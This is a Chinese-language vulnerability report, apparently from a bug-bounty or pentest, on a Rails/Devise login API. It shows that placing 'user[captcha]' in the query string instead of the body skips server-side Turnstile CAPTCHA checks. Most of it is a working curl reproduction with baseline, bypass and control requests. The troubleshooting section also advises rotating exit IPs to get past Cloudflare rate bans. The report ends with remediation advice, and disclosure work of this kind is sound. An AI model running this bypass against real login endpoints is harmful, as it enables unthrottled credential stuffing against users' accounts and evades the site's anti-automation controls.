# Rails/Devise 登录 Turnstile 闸门：`user[captcha]` 放 query 即整段跳过

## 一句话

`POST /api/users/sign_in` 的服务端 Turnstile 校验只读 **body 里的 `params[:user][:captcha]`**。把该参数改放到 **query string**、登录凭据仍留 body 后，验证码校验分支被整体跳过：响应从 `400 {"errors":{"captcha":"turnstile_token_missing"}}` 变为 `401 {"errors":{"unauthorized":"..."}}`（Devise 认证层信封）。等于反自动化闸门完全失效，登录接口可无 token 无限次提交。

## 前置条件

- 目标为 **Rails + Devise** 后端（登录返回 `{"errors":{...}}` 信封 + `x-runtime` 头 + `_casino_session` 之类 Devise session cookie）。
- 登录接口在服务端强制 Turnstile（无 token 时返回 `turnstile_token_missing`）。
- 任意一组待验证凭据；**不需要真实 Turnstile token**。
- 出口 IP 可能被 CF 按 IP 冻结（`429 / 17B error code: 1015`），需可轮换出口。

## 复现步骤

### 0) 基线：证明闸门存在（必须做，否则无法归因）

```bash
H=https://api.<target>
curl -sS --noproxy '*' -D - -X POST "$H/api/users/sign_in" \
  -H 'Accept: application/json' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'user%5Bemail%5D=probe%40example.com&user%5Bpassword%5D=Zz37438%21pass'
# 期望 400 / 48B
# {"errors":{"captcha":"turnstile_token_missing"}}
# x-runtime: 0.010243
```

### 1) 定位闸门读取的确切键（可选但强烈建议）

```bash
# 加 user[captcha]=dummyTok → 400 turnstile_token_invalid（且 x-runtime 慢约 5 倍，说明真去 siteverify）
curl -sS --noproxy '*' -X POST "$H/api/users/sign_in" \
  -H 'Accept: application/json' -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'user%5Bemail%5D=probe%40example.com&user%5Bpassword%5D=Zz37438%21pass&user%5Bcaptcha%5D=dummyTok'
# {"errors":{"captcha":"turnstile_token_invalid"}}
```

试过但**不被读取**的键（全部仍 `turnstile_token_missing`）：`user[turnstile_token]`、`user[cf_turnstile_response]`、头 `X-Turnstile-Token`、顶层 `captcha`、顶层 `turnstile_token`、`cf-turnstile-response`、`g-recaptcha-response`。
⇒ 闸门读的确切键是 **`params[:user][:captcha]`**。

### 2) 绕过（核心）

```bash
# 把 user[captcha] 挪到 query，凭据留 body
curl -sS --noproxy '*' -D - -X POST \
  "$H/api/users/sign_in?user%5Bcaptcha%5D=dummyTok" \
  -H 'Accept: application/json' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'user%5Bemail%5D=probe%40example.com&user%5Bpassword%5D=Zz37438%21pass'
# 命中：401 / 79B
# {"errors":{"unauthorized":"You need to sign in or sign up before continuing."}}
# x-runtime: 0.015180
# Set-Cookie: _casino_session=...（匿名会话照常签发）
```

### 3) 双证：任意 token 值都得到同一信封（证明校验未执行）

```bash
# token 换 qTok，且 body 里再叠加一个 user[captcha]=bTok
curl -sS --noproxy '*' -X POST \
  "$H/api/users/sign_in?user%5Bcaptcha%5D=qTok" \
  -H 'Accept: application/json' -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-binary 'user%5Bemail%5D=probe%40example.com&user%5Bpassword%5D=Zz37438%21pass&user%5Bcaptcha%5D=bTok'
# 401 / 79B，响应体 md5 与第 2 步完全相同（6cabd6bc30）
```

### 4) 反向对照（证明不是"闸门整体失效"，而是位置相关）

```bash
# 凭据放 query、body 为空或无关
curl -sS --noproxy '*' -X POST \
  "$H/api/users/sign_in?user%5Bemail%5D=probe%40example.com&user%5Bpassword%5D=Zz37438%21pass" \
  -H 'Accept: application/json' -H 'Content-Type: application/x-www-form-urlencoded' --data-binary ''
# 仍 400 turnstile_token_missing ⇒ 位置分离才是关键变量
```

## 判据

**成立**需同时满足：
1. 基线无 token → `400` 且 `errors.captcha = turnstile_token_missing`；
2. body 带 dummy token → `400` 且 `errors.captcha = turnstile_token_invalid`（且耗时明显变长，说明真调 siteverify）；
3. **token 移到 query** → 不再返回任何 captcha 错误，而是 `401` Devise 未认证信封；
4. 不同 token 值 / body 再叠加 token 均得到**逐字节相同**的 401 响应；
5. 反向对照（凭据放 query）仍 400 ⇒ 排除"闸门彻底失效"。

## 影响边界（如实，不要夸大）

- 已坐实：作为反自动化控制的人机校验被整体跳过，登录接口可在无任何合法 Turnstile token 下被无限次提交（凭据强度验证面被打开）。
- **未坐实**：6 种封帧下均未出现 `422 wrong_password`、`201` 或带用户身份的 Set-Cookie；`401` 是 Devise 统一未认证信封，"正确口令是否会被实际校验并放行"未完成三态盲判。
- 因此本条**只宣称闸门绕过**，不宣称账号接管/有效会话取得。定 medium。

## 失败时的常见原因

1. **把 token 放 body（最常见）**：那就走真实 siteverify → `turnstile_token_invalid`，看起来"绕过失败"。
2. **URL 编码错**：`user[captcha]` 必须编码成 `user%5Bcaptcha%5D`；未编码在部分代理/网关会被改写。
3. **闸门读的是别的键**：先用第 1 步的键矩阵确认，别假设。
4. **出口被 CF 冻结**：`429 / 17B {"error code":1015}` 是 IP 级封禁，换出口重试，不是接口结论。
5. **两个域名/两套后端**：`api.<domain>` 与 `www.<domain>/<proxy-prefix>/users/sign_in` 可能是同一后端镜像，两个都测一遍再下结论。
6. **只看到 401 就以为登录成功**：401 是 Devise 未认证信封，不代表凭据正确；必须做三态（正确口令/错误口令/不存在账号）盲判才可宣称接管。

## 修复建议

Turnstile 校验必须读取**合并后**的参数（`params[:user][:captcha]` 或 `request.params` 统一取值），并对 query/body/multipart/JSON 四种封帧统一处理；校验失败必须短路所有认证分支；对登录接口加 IP+账号双维度限速。